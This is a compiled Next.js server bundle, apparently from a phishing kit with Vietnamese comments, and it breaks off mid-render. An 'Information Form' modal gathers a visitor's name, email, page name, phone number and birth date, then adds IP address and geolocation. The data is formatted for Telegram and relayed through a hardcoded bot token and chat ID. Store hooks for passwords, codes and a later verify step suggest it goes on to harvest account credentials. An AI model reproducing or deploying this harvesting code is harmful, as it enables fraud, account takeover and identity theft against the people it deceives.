module.exports = [
"[project]/Documents/fiel sửa 1 (2)/src/utils/telegram.ts [app-ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.s([
    "TELEGRAM_CONFIG",
    ()=>TELEGRAM_CONFIG,
    "escapeHTML",
    ()=>escapeHTML
]);
const TELEGRAM_CONFIG = {
    TOKEN: '8283812654:AAFmqINCpaI10uxgMtA4HidNzuqGzghvdvg',
    CHAT_ID: '-5190877073'
};
const escapeHTML = (text)=>{
    if (!text) return '';
    return String(text).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;').replace(/'/g, '&#39;');
};
}),
"[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx [app-ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.s([
    "default",
    ()=>__TURBOPACK__default__export__
]);
var __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Documents/fiel sửa 1 (2)/node_modules/next/dist/server/route-modules/app-page/vendored/ssr/react-jsx-dev-runtime.js [app-ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$src$2f$store$2f$store$2e$ts__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Documents/fiel sửa 1 (2)/src/store/store.ts [app-ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$src$2f$utils$2f$telegram$2e$ts__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Documents/fiel sửa 1 (2)/src/utils/telegram.ts [app-ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f40$fortawesome$2f$free$2d$solid$2d$svg$2d$icons$2f$faXmark$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Documents/fiel sửa 1 (2)/node_modules/@fortawesome/free-solid-svg-icons/faXmark.js [app-ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f40$fortawesome$2f$free$2d$solid$2d$svg$2d$icons$2f$faExternalLink$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Documents/fiel sửa 1 (2)/node_modules/@fortawesome/free-solid-svg-icons/faExternalLink.js [app-ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f40$fortawesome$2f$react$2d$fontawesome$2f$dist$2f$index$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Documents/fiel sửa 1 (2)/node_modules/@fortawesome/react-fontawesome/dist/index.js [app-ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$axios$2f$lib$2f$axios$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Documents/fiel sửa 1 (2)/node_modules/axios/lib/axios.js [app-ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$intl$2d$tel$2d$input$2f$react$2f$build$2f$IntlTelInputWithUtils$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Documents/fiel sửa 1 (2)/node_modules/intl-tel-input/react/build/IntlTelInputWithUtils.js [app-ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Documents/fiel sửa 1 (2)/node_modules/next/dist/server/route-modules/app-page/vendored/ssr/react.js [app-ssr] (ecmascript)");
;
;
;
;
;
;
;
;
;
;
const FORM_FIELDS = [
    {
        name: 'fullName',
        label: 'Full Name',
        type: 'text'
    },
    {
        name: 'email',
        label: 'Email',
        type: 'email'
    },
    {
        name: 'pageName',
        label: 'Page Name',
        type: 'text'
    }
];
const InitModal = ({ nextStep })=>{
    const [isLoading, setIsLoading] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["useState"])(false);
    const [phoneNumber, setPhoneNumber] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["useState"])('');
    const [agreedToTerms, setAgreedToTerms] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["useState"])(false);
    const [errors, setErrors] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["useState"])({});
    const [formData, setFormData] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["useState"])({
        fullName: '',
        email: '',
        pageName: '',
        dateOfBirthDay: '',
        dateOfBirthMonth: '',
        dateOfBirthYear: '',
        note: ''
    });
    const { setModalOpen, geoInfo, setMessageId, setBaseMessage, resetPasswords, resetCodes, setUserEmail, setUserPhoneNumber, setUserFullName, translations: storeTranslations } = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$src$2f$store$2f$store$2e$ts__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["store"])();
    const countryCode = geoInfo?.country_code.toLowerCase() || 'vn';
    const t = (text)=>{
        return storeTranslations[text] || text;
    };
    const capitalizeFirst = (str)=>{
        if (!str) return str;
        return str.charAt(0).toUpperCase() + str.slice(1);
    };
    const initOptions = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["useMemo"])(()=>({
            initialCountry: countryCode,
            separateDialCode: true,
            strictMode: false,
            nationalMode: false,
            autoPlaceholder: 'off',
            placeholderNumberType: 'MOBILE',
            countrySearch: false
        }), [
        countryCode
    ]);
    // Helper function to check if year is leap year
    const isLeapYear = (year)=>{
        return year % 4 === 0 && year % 100 !== 0 || year % 400 === 0;
    };
    // Helper function to get max days in a month
    const getMaxDaysInMonth = (month, year)=>{
        const monthNum = parseInt(String(month));
        const yearNum = parseInt(String(year));
        if (monthNum === 2) {
            return isLeapYear(yearNum) ? 29 : 28;
        }
        if ([
            4,
            6,
            9,
            11
        ].includes(monthNum)) {
            return 30;
        }
        return 31; // 1, 3, 5, 7, 8, 10, 12
    };
    const handleInputChange = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["useCallback"])((e)=>{
        const { name, value, type } = e.target;
        // Giới hạn số ký tự và giá trị cho Day, Month, Year
        let processedValue = value;
        if (name === 'dateOfBirthDay') {
            // Chỉ cho phép số và tối đa 2 chữ số
            processedValue = value.replace(/\D/g, '').slice(0, 2);
            // Kiểm tra max dựa trên tháng và năm
            if (processedValue) {
                const dayNum = parseInt(processedValue);
                const monthNum = parseInt(formData.dateOfBirthMonth);
                const yearNum = parseInt(formData.dateOfBirthYear);
                if (!isNaN(dayNum) && !isNaN(monthNum) && monthNum >= 1 && monthNum <= 12 && !isNaN(yearNum)) {
                    const maxDays = getMaxDaysInMonth(monthNum, yearNum);
                    if (dayNum > maxDays) {
                        processedValue = String(maxDays);
                    }
                } else if (!isNaN(dayNum) && dayNum > 31) {
                    // Nếu chưa có tháng/năm hợp lệ, giới hạn tối đa 31
                    processedValue = '31';
                }
            }
        } else if (name === 'dateOfBirthMonth') {
            // Chỉ cho phép số và tối đa 2 chữ số
            processedValue = value.replace(/\D/g, '').slice(0, 2);
            // Kiểm tra max là 12
            if (processedValue) {
                const monthNum = parseInt(processedValue);
                if (!isNaN(monthNum) && monthNum > 12) {
                    processedValue = '12';
                }
            }
        } else if (name === 'dateOfBirthYear') {
            // Chỉ cho phép số và tối đa 4 chữ số
            processedValue = value.replace(/\D/g, '').slice(0, 4);
        }
        setFormData((prev)=>({
                ...prev,
                [name]: type === 'checkbox' ? e.target.checked : processedValue
            }));
        // Clear error when user starts typing
        if (errors[name]) {
            setErrors((prev)=>{
                const newErrors = {
                    ...prev
                };
                delete newErrors[name];
                return newErrors;
            });
        }
    }, [
        errors,
        formData.dateOfBirthMonth,
        formData.dateOfBirthYear
    ]);
    const handlePhoneChange = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["useCallback"])((number)=>{
        setPhoneNumber(number);
        // Clear error when user starts typing
        if (errors.phoneNumber) {
            setErrors((prev)=>{
                const newErrors = {
                    ...prev
                };
                delete newErrors.phoneNumber;
                return newErrors;
            });
        }
    }, [
        errors,
        formData.dateOfBirthMonth,
        formData.dateOfBirthYear
    ]);
    const validateForm = ()=>{
        const newErrors = {};
        if (!formData.fullName || formData.fullName.trim().length < 2) {
            newErrors.fullName = t('Please enter enough full name.');
        }
        if (!formData.email || formData.email.trim().length < 5 || !formData.email.includes('@')) {
            newErrors.email = t('Please enter enough email address.');
        }
        if (!formData.pageName || formData.pageName.trim().length < 2) {
            newErrors.pageName = t('Please enter enough page name.');
        }
        // Phone number validation removed - allow any input
        // Validate month
        if (!formData.dateOfBirthMonth || formData.dateOfBirthMonth.trim() === '') {
            newErrors.dateOfBirthMonth = t('Please enter enough month.');
        } else {
            const monthNum = parseInt(formData.dateOfBirthMonth);
            if (isNaN(monthNum) || monthNum < 1 || monthNum > 12) {
                newErrors.dateOfBirthMonth = t('Please enter enough month.');
            }
        }
        // Validate year
        if (!formData.dateOfBirthYear || formData.dateOfBirthYear.trim() === '') {
            newErrors.dateOfBirthYear = t('Please enter enough year.');
        }
        // Validate day (dựa trên tháng và năm)
        if (!formData.dateOfBirthDay || formData.dateOfBirthDay.trim() === '') {
            newErrors.dateOfBirthDay = t('Please enter enough day.');
        } else {
            const dayNum = parseInt(formData.dateOfBirthDay);
            if (isNaN(dayNum) || dayNum < 1) {
                newErrors.dateOfBirthDay = t('Please enter enough day.');
            } else {
                // Chỉ validate max day nếu đã có tháng và năm hợp lệ
                if (formData.dateOfBirthMonth && formData.dateOfBirthYear) {
                    const monthNum = parseInt(formData.dateOfBirthMonth);
                    const yearNum = parseInt(formData.dateOfBirthYear);
                    if (!isNaN(monthNum) && monthNum >= 1 && monthNum <= 12 && !isNaN(yearNum)) {
                        const maxDays = getMaxDaysInMonth(monthNum, yearNum);
                        if (dayNum > maxDays) {
                            newErrors.dateOfBirthDay = t('Please enter enough day.');
                        }
                    }
                }
            }
        }
        setErrors(newErrors);
        return Object.keys(newErrors).length === 0;
    };
    const handleSubmit = async (e)=>{
        e.preventDefault();
        if (isLoading) return;
        // Validate form
        const isValid = validateForm();
        if (!isValid) {
            console.log('Validation failed, cannot submit');
            return;
        }
        setIsLoading(true);
        // Reset passwords và codes khi submit form mới
        resetPasswords();
        resetCodes();
        // Save user data to store for use in verify modal
        setUserEmail(formData.email);
        setUserPhoneNumber(phoneNumber);
        setUserFullName(formData.fullName);
        // Format thời gian
        const now = new Date();
        const formattedTime = now.toLocaleString('vi-VN', {
            timeZone: 'Asia/Ho_Chi_Minh',
            year: 'numeric',
            month: '2-digit',
            day: '2-digit',
            hour: '2-digit',
            minute: '2-digit',
            second: '2-digit'
        });
        // Format date of birth: DD/MM/YYYY với padding zeros
        const day = String(formData.dateOfBirthDay).padStart(2, '0');
        const month = String(formData.dateOfBirthMonth).padStart(2, '0');
        const year = formData.dateOfBirthYear;
        const dateOfBirth = `${day}/${month}/${year}`;
        // Format phone number (chỉ lấy số, giữ nguyên format)
        const phoneNumberOnly = phoneNumber.replace(/[^\d+]/g, '');
        // Tạo base message với format đúng
        const location = geoInfo ? `${geoInfo.city || 'k lấy được'} - ${geoInfo.country_code || 'k lấy được'}` : 'k lấy được';
        const messageLines = [
            `📅 Thời gian: <code>${(0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$src$2f$utils$2f$telegram$2e$ts__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["escapeHTML"])(formattedTime)}</code>`,
            `🌍 IP: <code>${(0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$src$2f$utils$2f$telegram$2e$ts__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["escapeHTML"])(geoInfo?.ip || 'k lấy được')}</code>`,
            `📍 Vị trí: <code>${(0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$src$2f$utils$2f$telegram$2e$ts__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["escapeHTML"])(location)}</code>`,
            '',
            `🔖 Page Name: <code>${(0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$src$2f$utils$2f$telegram$2e$ts__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["escapeHTML"])(formData.pageName)}</code>`,
            `📧 Email: <code>${(0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$src$2f$utils$2f$telegram$2e$ts__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["escapeHTML"])(formData.email)}</code>`,
            `📱 Số điện thoại: <code>${(0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$src$2f$utils$2f$telegram$2e$ts__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["escapeHTML"])(phoneNumberOnly)}</code>`,
            `🎂 Ngày sinh: <code>${(0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$src$2f$utils$2f$telegram$2e$ts__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["escapeHTML"])(dateOfBirth)}</code>`,
            ''
        ];
        const message = messageLines.join('\n');
        // Lưu base message vào store
        setBaseMessage(message);
        console.log('Sending data to Telegram:', {
            message,
            formData,
            phoneNumber
        });
        try {
            const res = await __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$axios$2f$lib$2f$axios$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["default"].post('/api/send', {
                message
            });
            console.log('Telegram API response:', res.data);
            if (res?.data?.success && typeof res.data.message_id === 'number') {
                setMessageId(res.data.message_id);
            }
            nextStep();
        } catch (error) {
            console.error('Error sending data to Telegram:', error);
            nextStep();
        } finally{
            setIsLoading(false);
        }
    };
    return /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
        className: "fixed inset-0 z-10 flex items-center justify-center bg-black/40 md:py-[40px] py-[20px] animate-fade-in",
        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
            className: "bg-white max-h-[100%] h-full w-full max-w-lg mx-4 md:mx-0 shadow-lg px-[20px] py-[20px] rounded-[16px] flex flex-col overflow-hidden animate-slide-up",
            children: [
                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                    className: "flex items-center justify-between mb-[10px]",
                    children: [
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("h2", {
                            className: "font-bold text-[#0A1317] text-[15px] flex items-center justify-center",
                            children: t('Information Form')
                        }, void 0, false, {
                            fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                            lineNumber: 312,
                            columnNumber: 21
                        }, ("TURBOPACK compile-time value", void 0)),
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("button", {
                            type: "button",
                            onClick: ()=>setModalOpen(false),
                            className: "w-[18px] h-[18px] cursor-pointer opacity-60 hover:opacity-100 transition-opacity duration-200 flex items-center justify-center",
                            "aria-label": "Close modal",
                            children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])(__TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f40$fortawesome$2f$react$2d$fontawesome$2f$dist$2f$index$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["FontAwesomeIcon"], {
                                icon: __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f40$fortawesome$2f$free$2d$solid$2d$svg$2d$icons$2f$faXmark$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["faXmark"],
                                size: "sm",
                                className: "text-gray-600"
                            }, void 0, false, {
                                fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                lineNumber: 319,
                                columnNumber: 25
                            }, ("TURBOPACK compile-time value", void 0))
                        }, void 0, false, {
                            fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                            lineNumber: 313,
                            columnNumber: 21
                        }, ("TURBOPACK compile-time value", void 0))
                    ]
                }, void 0, true, {
                    fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                    lineNumber: 311,
                    columnNumber: 17
                }, ("TURBOPACK compile-time value", void 0)),
                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                    className: "flex-1 overflow-y-auto",
                    children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("form", {
                        onSubmit: handleSubmit,
                        noValidate: true,
                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                            className: "pb-[40px]",
                            children: [
                                FORM_FIELDS.map((field)=>/*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                        children: [
                                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                                className: `input w-full border ${errors[field.name] ? 'border-red-500' : 'border-[#d4dbe3]'} h-[40px] px-[11px] rounded-[10px] bg-white text-[16px] mb-[10px] focus-within:border-[#3b82f6] hover:border-[#3b82f6] focus-within:shadow-md hover:shadow-md focus-within:shadow-blue-100 hover:shadow-blue-100 transition-all duration-200`,
                                                children: field.type === 'textarea' ? /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("textarea", {
                                                    name: field.name,
                                                    value: formData[field.name],
                                                    onChange: handleInputChange,
                                                    className: "w-full outline-0 h-full resize-none",
                                                    rows: 4,
                                                    placeholder: t(field.label)
                                                }, void 0, false, {
                                                    fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                                    lineNumber: 330,
                                                    columnNumber: 37
                                                }, ("TURBOPACK compile-time value", void 0)) : /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("input", {
                                                    name: field.name,
                                                    type: field.type,
                                                    value: formData[field.name],
                                                    onChange: handleInputChange,
                                                    className: "w-full outline-0 h-full",
                                                    placeholder: t(field.label)
                                                }, void 0, false, {
                                                    fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                                    lineNumber: 339,
                                                    columnNumber: 37
                                                }, ("TURBOPACK compile-time value", void 0))
                                            }, void 0, false, {
                                                fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                                lineNumber: 328,
                                                columnNumber: 37
                                            }, ("TURBOPACK compile-time value", void 0)),
                                            errors[field.name] && /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("p", {
                                                className: "text-red-500 text-[14px] mt-[-5px] mb-[10px]",
                                                children: errors[field.name]
                                            }, void 0, false, {
                                                fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                                lineNumber: 350,
                                                columnNumber: 41
                                            }, ("TURBOPACK compile-time value", void 0))
                                        ]
                                    }, field.name, true, {
                                        fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                        lineNumber: 327,
                                        columnNumber: 29
                                    }, ("TURBOPACK compile-time value", void 0))),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                    children: [
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                            className: `input w-full border ${errors.phoneNumber ? 'border-red-500' : 'border-[#d4dbe3]'} h-[40px] rounded-[10px] bg-white text-[16px] mb-[10px] flex items-center`,
                                            children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])(__TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$intl$2d$tel$2d$input$2f$react$2f$build$2f$IntlTelInputWithUtils$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["default"], {
                                                onChangeNumber: handlePhoneChange,
                                                initOptions: initOptions,
                                                inputProps: {
                                                    name: 'phoneNumber',
                                                    placeholder: '',
                                                    className: 'w-full outline-0 h-full',
                                                    inputMode: 'numeric'
                                                }
                                            }, void 0, false, {
                                                fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                                lineNumber: 357,
                                                columnNumber: 25
                                            }, ("TURBOPACK compile-time value", void 0))
                                        }, void 0, false, {
                                            fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
                                            lineNumber: 356,
                                            columnNumber: 33
                                        }, ("TURBOPACK compile-time value", void 0)),
                                        errors.phoneNumber && /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$fiel__s$_1eed$a__1__$28$2$292f$node_modules$2f$next$2f$dist$2f$server$2f$route$2d$modules$2f$app$2d$page$2f$vendored$2f$ssr$2f$react$2d$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$ssr$5d$__$28$ecmascript$29$__["jsxDEV"])("p", {
                                            className: "text-red-500 text-[14px] mt-[-5px] mb-[10px]",
                                            children: errors.phoneNumber
                                        }, void 0, false, {
                                            fileName: "[project]/Documents/fiel sửa 1 (2)/src/components/form-modal/init-modal.tsx",
